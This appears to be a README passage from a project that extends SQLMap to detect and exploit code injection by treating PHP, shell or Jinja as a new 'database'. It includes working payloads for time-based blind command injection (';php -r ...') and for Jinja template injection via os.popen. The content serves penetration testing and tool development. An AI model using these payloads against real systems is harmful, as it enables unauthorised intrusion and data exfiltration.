
If you have followed me so far, then you have probably understood what I am trying to do.

One question arises: What will happen if I add support for a new database, but instead of using the syntax of an SQL database such as MySql, or MSSQL, I use the syntax of PHP?

Well SQLMap will "almost" detect and exploit the Injection on the new "Database". 

I say almost, because there are some minor changes which must be done, in order for SQLMap to choose the correct **INFERENCE CHAR** which must be used. 

**INFERENCE CHARS** are defined in `lib/core/settings.py` and are the "equal", "greater than", "lower than" and so on characters, which are being used. These characters are the same for all the SQL Databases but not the same for all "Codes". Thus, this is a minor problem we have to dealt with.

The best way to understand how to add support for a new SQL database or a new "Database" like the "PHP Database" is to perform a diff with the SQLMap and see the changes.

I will write down a few things in the "Adding support for... PHP Databases" wiki page , but this is not a tutorial on "how to add support for a new database".

## Some notes first on Code Injections with the ("abused") SQLMap

Adding support for Code Injections is the same thing as adding support for a new SQL Database (with some extra checks in order to use the proper "INFERENCE CHAR".)

This means that if you want to add support for PHP Code injections, you will have to add support for a new **PHP "Database"**. When you want to add support for SHELL Injections (Command Injections if you prefer it), you will have to add support for **SHELL "Database**. The same can be done in order to add support for "Python Injection" or probably for "Template Injection", "PowerShell Injection" etc.

SQLMap does not care about where you injecting, but the context in which it will try to use its queries in order to exfiltrate. 

Let me put it in another way: If you have a Command Injection, and you specify the following payload/vector:

```xml
    <test>
        <title>Bash Injection - PHP inline (Time Based Exf)</title>
        <stype>5</stype>
        <level>1</level>
        <risk>1</risk>
        <clause>0</clause>
        <where>1</where>
        <vector>;php -r 'if([INFERENCE]){sleep([SLEEPTIME]);}else{sleep(0);}'</vector>
        <request>
            <payload>;php -r 'if([RANDNUM] == [RANDNUM]){sleep([SLEEPTIME]);}else{sleep(0);}'</payload>
        </request>
        <response>
            <time>[SLEEPTIME]</time>
        </response>
        <details>
            <dbms>PHP</dbms>
            <dbms_version>&gt;= 5.0.12</dbms_version>
        </details>
    </test>
```
It will use your "PHP Database" in order to exfiltrate data. It will use PHP code in order to exfiltrate data. 

As an additional example, a payload like the following would detect a Jinja Template injection, by taking advantage of the support for the "PHP Database". 🤯🤯🤯:

```xml
    <test>
        <title>Jinja Injection - PHP inline (Time Based Exf)</title>
        <stype>5</stype>
        <level>1</level>
        <risk>1</risk>
        <clause>0</clause>
        <where>1</where>
        <vector>{{config.__class__.__init__.__globals__["os"].popen("php -r \"if([INFERENCE]){sleep([SLEEPTIME]);}else{sleep(0);}\"").read()}}</vector>
        <request>
            <payload>{{config.__class__.__init__.__globals__["os"].popen("php -r \"if([RANDNUM] == [RANDNUM]){sleep([SLEEPTIME]);}else{sleep(0);}\"").read()}}</payload>
        </request>
        <response>
            <time>[SLEEPTIME]</time>
        </response>
        <details>
            <dbms>PHP</dbms>
            <dbms_version>&gt;= 5.0.12</dbms_version>
        </details>
    </test>
```


In the above examples, you only need support for **PHP "Databases"** . You are "cheating", by converting the Command Injection in the proper format, in order for SQLMap to exploit it by using its support for "PHP Injection" or "PHP Database" if you prefer it (apparently you will have to add this support).

For sure you will understand more, with "hands on" .

Keep in mind, that it is better to keep things clean (for sure I have not done that in this project ! ). Thus, it's better to add support for **SHELL "Database"** or for **Jinja "Database"**, etc and not "cheating" by adding payloads which "convert" the code injection to the correct form, by using for example **php -r ''** . 

In this project I have also added support for SHELL, but there is still work which must be done.
